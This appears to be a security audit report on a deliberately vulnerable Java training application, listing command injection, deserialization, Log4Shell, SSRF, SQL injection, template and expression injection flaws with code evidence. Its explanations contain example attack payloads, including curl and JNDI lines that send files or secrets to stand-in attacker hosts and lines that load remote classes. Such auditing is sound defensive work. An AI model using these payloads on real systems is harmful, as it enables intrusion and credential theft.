
## src/main/java/org/joychou/RMI/Server.java

_No vulnerabilities found._

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-supplied `filepath` request parameter is concatenated directly into a string that is passed to `sh -c`. Because the command runs through a shell, an attacker can inject arbitrary shell metacharacters and commands, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` or `` `id` `` / `$(whoami)`. This yields unauthenticated remote code execution on the server, and the command output is returned in the HTTP response, giving the attacker direct read-back of results (full system compromise).

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command executed via `sh -c`. An attacker can send a request with a header such as `Host: hacked by joychou;cat /etc/passwd` (or `Host: x && curl attacker.com/$(cat /etc/passwd | base64)`) to execute arbitrary commands on the server. No authentication is required, so this is unauthenticated remote code execution with output returned in the response body.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin in Access-Control-Allow-Origin with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint blindly copies the attacker-supplied `Origin` header into the `Access-Control-Allow-Origin` response header and simultaneously enables `Access-Control-Allow-Credentials: true`. An attacker can host a page on any domain that issues a cross-origin `fetch('https://victim-host/cors/vuln/origin', {credentials: 'include'})`; the browser will accept the response because the ACAO header matches the attacker's origin and credentials are allowed. Any victim visiting the attacker's page while authenticated (session cookie) leaks the authenticated response body (`{"name": "JoyChou", "phone": "18200001111"}`, or any other data under the same session) directly to attacker-controlled JavaScript. This is a classic exploitable CORS misconfiguration allowing cross-origin data theft.

### [LOW] Permissive wildcard CORS exposes response data to any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint returns personal information (`name`, `phone`) with `Access-Control-Allow-Origin: *`, so JavaScript on any website can read the full response via `fetch`/`XMLHttpRequest` without restriction. Because credentials cannot be used with `*`, the impact is limited to reading this endpoint's (non-credentialed) response content, making it a lower-severity CORS misconfiguration than a fully reflected origin.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The value of the `rememberMe` cookie is fully attacker-controlled and is Base64-decoded and passed directly to `ObjectInputStream.readObject()` without any class filtering. An attacker can craft a serialized payload with a known gadget chain (e.g., ysoserial `CommonsCollections5`, as noted in the code's own comment) present on the classpath to achieve arbitrary remote code execution on the server. This is the classic "rememberMe" deserialization RCE pattern.

### [HIGH] Jackson polymorphic deserialization via `enableDefaultTyping` leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91-93`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized with an `ObjectMapper` that has default typing enabled and targets `Object.class`. This allows an attacker to specify arbitrary classes via JSON polymorphic type annotations (e.g., `["com.x.Y", {...}]`), instantiating them and invoking setters with attacker-controlled values. Any gadget class on the classpath (e.g., `JndiRealmFactory`/JNDI lookup classes, as hinted by the commented payload in the code) can be abused to achieve remote code execution, such as via JNDI injection leading to LDAP/RMI-based class loading.

### [LOW] Deserialization filter relies on a bypassable blacklist
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The endpoint deserializes attacker-controlled cookie data and protects it only with `AntObjectInputStream`, which per the code comment uses a class blacklist. Blacklist-based deserialization filters are a weak mitigation: any gadget class not present in the blacklist (including gadgets from other libraries on the classpath or future/unknown chains) can still be used for exploitation. A whitelist-based `ObjectInputFilter` (allow-list of expected classes) or avoiding native deserialization of untrusted data entirely would be required to properly mitigate this.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson insecure deserialization of user-controlled JSON (autoType)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The HTTP endpoint `POST /fastjson/deserialize` passes the raw, attacker-controlled request body directly to fastjson's `JSON.parseObject()` without disabling autoType or using a `ParserConfig` with `safeMode`/an allowlist of classes. When fastjson's autoType feature is enabled (default in older fastjson versions, or via `ParserConfig.setAutoTypeSupport(true)` / `Feature.SupportAutoType` in newer ones), an attacker can supply a JSON payload containing `{"@type":"..."}` targeting known fastjson gadgets (e.g., `JdbcRowSetImpl` for JNDI/LDAP injection, `TemplatesImpl` as demonstrated in the `main` method of this very file) to achieve Remote Code Execution. The included `main` method hardcodes a working `TemplatesImpl` bytecode gadget that executes `Runtime.exec("open -a Calculator")`, confirming the intended attack vector against this parser. Impact is full server compromise. Even without `Feature.SupportNonPublicField` (which the endpoint does not pass), numerous gadget classes reachable via autoType require only public setters/getters, so the endpoint remains exploitable. Remedy: upgrade fastjson to a patched version, disable autoType (`safeMode`), and never parse untrusted input with autoType enabled.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in unrestricted file upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `/file/upload` endpoint writes the uploaded file to disk using the client-controlled `file.getOriginalFilename()` with no sanitization, no allowlist of file types, and no authentication check. An attacker can supply a filename containing traversal sequences (e.g., `../../../../etc/cron.d/pwn` or `../../webapps/app/shell.jsp`) to write arbitrary content to arbitrary filesystem paths writable by the application. Impact includes remote code execution (e.g., overwriting cron jobs, SSH keys, application startup scripts, or dropping a webshell if the directory is web-served). Even where Spring's multipart resolver may strip some path components, relying on `getOriginalFilename` for the destination path without `Paths.get(filename).getFileName()` normalization or a server-generated name is a concrete path traversal/unrestricted upload weakness.

### [HIGH] Path Traversal in "picture-only" upload endpoint bypassing validation
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92`
- **CWE**: CWE-22
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
...
String filePath = UPLOADED_FOLDER + fileName;
...
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `/file/upload/picture` endpoint also derives the destination path from the client-supplied original filename. Although the suffix, MIME type, and image-content checks restrict uploads to valid images with picture extensions, the filename itself is never sanitized. An attacker can send a valid image file named e.g. `../../../home/user/.ssh/authorized_keys.jpg` or `../../conf/app-config.jpg`; the suffix check (last `.` is `.jpg`) passes, `ImageIO.read` succeeds because the content is a real image, and the file is written outside `/tmp/` via the traversal sequence. This allows overwriting arbitrary files with attacker-controlled (image) content, which can lead to denial of service or code execution depending on which files are overwritten. Additionally, since the file is stored with its original name in a predictable location and served context is `/tmp/`, uploaded content is written without any randomized name, enabling predictable file placement.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```
String token = JwtUtils.generateTokenByJavaJwt(loginUser);
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token is stored in the `USER_COOKIE` cookie with `Secure` set, but `cookie.setHttpOnly(true)` is never called. The cookie is therefore readable by JavaScript, so any XSS vulnerability (stored, reflected, or in a same-origin dependency) allows an attacker to exfiltrate the JWT and replay it to impersonate the user for its full 1-day lifetime, defeating the session mechanism. Adding the `HttpOnly` attribute (and ideally `SameSite`) would mitigate cookie theft via script injection.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection in user-controlled log message
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-supplied request parameter `token` is passed directly to the Log4j 2 logger. If a vulnerable Log4j 2 version (< 2.15.0, before CVE-2021-44228 was fixed) is on the classpath — which the code's own comment ("Fix: Update log4j to lastet version") and the embedded `${jndi:ldap://...}` PoC strongly indicate — message lookups are enabled by default. An attacker sends `GET /log4j?token=${jndi:ldap://attacker.com/Exploit}`, causing the logging framework to resolve the JNDI reference and fetch/load a remote class from the attacker-controlled LDAP/RMI server, resulting in unauthenticated remote code execution on the application server. Even in versions where remote class loading is disabled, the JNDI lookup still allows exfiltration of environment variables/secrets (e.g., via `${jndi:ldap://attacker/${env:AWS_SECRET_ACCESS_KEY}}`) and SSRF-style callbacks. The `main` method at line 26 confirms the developer intends this to demonstrate the RCE PoC.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal / Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
```java
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    } else {
        return "File doesn't exist or is not a file.";
    }
}
```
- **Explanation**: The `filepath` request parameter is passed directly, without any validation or sanitization, to `new File(imgFile)` / `Paths.get(imgFile)` and its contents are read and returned to the client (Base64-encoded). An attacker can supply an absolute path (e.g., `filepath=/etc/passwd`) or a relative traversal sequence (e.g., `filepath=../../../../../etc/passwd`, as documented in the code's own comment at line 22) to read arbitrary files on the server. This allows exfiltration of sensitive data such as configuration files, credentials (`application.properties`, private keys, `/etc/shadow` where readable), and source code. The file contents are returned in the HTTP response, making exploitation straightforward and fully weaponizable with a single GET request.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Arbitrary Code Execution via Unsanitized QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/qlexpress/vuln1` endpoint takes the raw HTTP request body and passes it directly as an expression to `ExpressRunner.execute()` with no sandboxing or validation. QLExpress is a full scripting/expression language that can invoke arbitrary Java classes and methods. An attacker can send a request body such as the payload shown in the code's own comment:

```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Exploit').newInstance();
```

This loads and instantiates an attacker-controlled class from a remote URL, resulting in unauthenticated remote code execution (RCE) on the server. Even without remote loading, the attacker can execute arbitrary Java API calls (e.g., `Runtime.getRuntime().exec(...)`, file read/write) to fully compromise the host. The `runner.execute(express, context, null, true, false)` call enables class/method invocation, making the impact complete server takeover.

Note: the `/qlexpress/sec` endpoint demonstrates the correct mitigation — `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` combined with `addSecureMethod(...)` restrictions — but this protection is absent from `vuln1`.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Remote Code Execution via unsanitized command in Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78 (Improper Neutralization of Special Elements used in an OS Command)
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()`. Any unauthenticated attacker can send `GET /rce/runtime/exec?cmd=id` (or any command) and have it executed with the privileges of the application server, and the command output is returned in the HTTP response. This is a direct, unauthenticated remote code execution.

### [CRITICAL] Remote Code Execution via ProcessBuilder with attacker-controlled shell command
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78 (Improper Neutralization of Special Elements used in an OS Command)
- **Evidence**:
```java
@GetMapping("/ProcessBuilder")
public String processBuilder(String cmd) {
    ...
    String[] arrCmd = {"/bin/sh", "-c", cmd};
    ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
    Process p = processBuilder.start();
```
- **Explanation**: The `cmd` request parameter is passed to `/bin/sh -c`, so full shell syntax (pipes, redirections, command substitution) is available to the attacker. A request such as `GET /rce/ProcessBuilder?cmd=cat%20/etc/passwd` executes arbitrary commands unauthenticated; the output is echoed back in the response.

### [CRITICAL] Remote Code Execution via JavaScript engine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is embedded into a Nashorn `load()` call and evaluated. An attacker hosts a JavaScript file (e.g., `var x=java.lang.Runtime.getRuntime().exec("whoami");`) and requests `GET /rce/jscmd?jsurl=http://attacker.com/evil.js`. Nashorn's `load()` fetches and executes the remote script, which can access arbitrary Java classes, resulting in unauthenticated remote code execution. The string interpolation also allows quote-breaking to inject arbitrary JS.

### [CRITICAL] Unsafe YAML deserialization leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: SnakeYAML's `Yaml.load()` with the default constructor allows instantiating arbitrary Java classes via `!!` type tags. An attacker sends a payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker.com/payload.jar"]]]]` to `GET /rce/vuln/yarm?content=...`, causing the server to load and instantiate classes from an attacker-controlled JAR, yielding unauthenticated remote code execution (as documented in the code's own POC comment).

### [CRITICAL] Remote Code Execution via GroovyShell evaluation of attacker-supplied code
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code. An attacker sends `GET /rce/groovy?content="whoami".execute()` (or `"cat /etc/passwd".execute().text`) to execute arbitrary code/commands unauthenticated with the application's privileges.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The attacker-controlled `username` request parameter is concatenated directly into the SQL query and executed with a plain `Statement`. An attacker can request `/sqli/jdbc/vuln?username=' OR '1'='1` to bypass the WHERE clause and dump all users (usernames and password hashes are returned in the response), or use `UNION SELECT`/stacked techniques to extract arbitrary data from the database.

### [CRITICAL] SQL Injection despite use of PreparedStatement (concatenation before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string *before* it is passed to `prepareStatement`, so no parameterization occurs. The same payload as the plain-Statement case (`/sqli/jdbc/ps/vuln?username=' OR '1'='1`) yields full data exposure; PreparedStatement only protects when user input is bound via `?` placeholders with `setString`.

### [HIGH] SQL Injection in MyBatis mapper via `${}` interpolation (findByUserNameVuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` request parameter is passed to a MyBatis mapper whose query interpolates it with `${}` instead of `#{}` (as documented in the endpoint's own comment: `select * from users where username = 'joychou' or '1'='1'`). An attacker can send `/sqli/mybatis/vuln01?username=' OR '1'='1` to return every user record, or craft UNION-based payloads to read arbitrary tables. The controller performs no validation or sanitization before passing the value through.

### [HIGH] SQL Injection in MyBatis mapper via `${}` interpolation (findByUserNameVuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Same flaw as vuln01 — the unsanitized `username` parameter reaches a mapper that interpolates it into the query with `${}` (comment shows `... like '%joychou' or '1'='1%'`). The quote-termination of the LIKE clause allows an attacker to inject arbitrary SQL conditions and extract the full users table.

### [HIGH] SQL Injection in ORDER BY clause via unvalidated `sort` parameter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause using `${}` (per the endpoint comment: `select * from users order by id desc-- asc`). Since bind parameters cannot be used for column/order identifiers, this is only safe with a strict allow-list, which is absent here. An attacker can inject `/sqli/mybatis/orderby/vuln03?sort=id desc--` to alter query semantics, and — because the query results are returned to the client — can combine ORDER BY manipulation with conditional/error-based or time-based (e.g., `IF(...,SLEEP(5),0)`) techniques to blind-extract database contents. Note the "secured" variant at line 242 uses a blacklist-based `SecurityUtil.sqlFilter`, which is bypassable and not a complete fix.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection()` with no protocol whitelist, no IP/host validation, and no SSRF hook. An attacker can request `file:///etc/passwd` to read arbitrary local files, `http://169.254.169.254/latest/meta-data/` to steal cloud instance credentials, or probe/attack internal services. The comment at line 42 even documents the file-read exploit.

### [CRITICAL] SSRF / arbitrary file read via `URL.openStream()` in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-130`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
```
- **Explanation**: The raw user-supplied URL is opened with `openStream()` and the response body is streamed back to the attacker. `URL` supports `file`, `ftp`, `http`, `jar`, `netdoc` protocols, so `?url=file:///etc/passwd` reads arbitrary files and `?url=http://internal-host/` performs SSRF against the internal network. The file content is returned directly in the HTTP response, making exfiltration trivial.

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No `SecurityUtil` check, protocol restriction, or SSRF hook is applied before making the request. An attacker can reach internal-only services (metadata endpoints, admin panels, Redis via gopher-like techniques on plain HTTP), and since redirects are followed by default, even an initially allowed external URL can be redirected to an internal target.

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The user-supplied URL is fetched server-side with Apache HttpAsyncClient without any validation or SSRF hook. Attackers can scan the internal network, access cloud metadata services, and interact with internal HTTP services, with the response body returned to the attacker.

### [HIGH] SSRF via user-controlled URL in `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which at least bans redirects), this endpoint calls `httpService.RequestHttp()`, which follows redirects and performs no URL/IP validation. An attacker can directly target internal hosts or use an external redirector to bypass naive host checks, accessing internal services and cloud metadata with the response returned to the attacker.

### [HIGH] SSRF via user-controlled URL in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` fetches the attacker-controlled URL server-side with no validation. Although redirects are not followed, an attacker can directly request internal IP addresses/hosts (e.g., `http://127.0.0.1:8080/`, `http://169.254.169.254/`) and read the response body, enabling internal service enumeration, data theft, and exploitation of internal admin interfaces.

### [HIGH] SSRF via DNS rebinding TOCTOU in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL is validated by resolving its hostname (`checkSSRFWithoutRedirect`), but the actual request via `HttpUtil.get(url)` performs a second, independent DNS resolution. By setting the DNS cache TTL to zero (line 310) and controlling a DNS server that returns a public IP during the check and an internal IP (e.g., `127.0.0.1` or `169.254.169.254`) on the second lookup, an attacker passes the validation and the subsequent request connects to an internal target — a classic check-then-use (TOCTOU) DNS rebinding SSRF.

### [LOW] Reflected content-disposition header value from user-controlled URL in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```java
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename embedded into the `content-disposition` header is derived from the attacker-controlled `url` parameter without sanitization. Depending on the servlet container, characters such as `%0d%0a` that survive URL parsing/decoding can inject additional header values (HTTP response splitting) or at minimum allow header value manipulation (e.g., injecting a second `fileName` or `filename*` parameter). Many modern containers block CR/LF in `setHeader`, which limits exploitability, hence LOW severity.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is bound directly from user input (Spring auto-binds the `template` query parameter) and passed unvalidated into `Velocity.evaluate()`. Velocity templates are executable: an attacker can supply template directives that perform arbitrary reflection, e.g. `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("open -a Calculator")`, which invokes `Runtime.getRuntime().exec()` on the server. This yields unauthenticated remote code execution with the privileges of the application — full server compromise (data theft, deployment of webshells, lateral movement). The fix, as noted in the code's own comment, is to never pass user-controlled data as a Velocity template; render user input as context variables instead.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection (unrestricted evaluation context)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:25-27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled request parameter `value` is parsed and evaluated as a SpEL expression using a `SpelExpressionParser` with the default `StandardEvaluationContext`, which allows type references and method invocation. An attacker can send e.g. `?value=T(java.lang.Runtime).getRuntime().exec("curl http://evil/shell.sh")` to execute arbitrary operating-system commands on the server, leading to full remote code execution and server compromise.

### [CRITICAL] SpEL Template Injection via TemplateParserContext with StandardEvaluationContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:36-41`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although the input is parsed as a template, the `TemplateParserContext` only means expressions must be wrapped in `#{...}`. The attacker fully controls the template text, so they can submit `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` (or URL-encoded equivalents). Because evaluation uses `StandardEvaluationContext`, type references and arbitrary method calls are permitted, resulting in unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring `redirect:` prefix with user-controlled URL
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly to the Spring `redirect:` view name, causing the server to emit an HTTP redirect to an arbitrary attacker-controlled destination (e.g., `/urlRedirect/redirect?url=https://evil.example.com/phishing`). An attacker can abuse this trusted endpoint for phishing campaigns, and because the redirect originates from the legitimate application domain, it can also be used to steal OAuth/access tokens delivered via redirect URIs or to bypass URL-allowlist-based defenses in browsers/email filters.

### [HIGH] Open Redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43-45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The user-supplied `url` parameter is written verbatim into the HTTP `Location` header, so the browser will follow the 301 redirect to any external site (e.g., `/urlRedirect/setHeader?url=https://evil.example.com`). Since 301 responses are aggressively cached by browsers, victims can be persistently redirected from the legitimate domain to a malicious one. Depending on the servlet container, header values containing control characters could also enable HTTP response splitting.

### [HIGH] Open Redirect via `sendRedirect` with unvalidated user input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:55-56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect()` without any validation, allowing an attacker to redirect victims to an arbitrary external URL (e.g., `/urlRedirect/sendRedirect?url=https://evil.example.com/login`). This enables phishing that appears to come from the trusted application domain and can be used to harvest tokens or credentials passed in redirect flows. Note that the same class contains a properly validated variant (`/sendRedirect/sec` using `SecurityUtil.checkURL`), confirming this endpoint is missing the intended control.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unfiltered request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
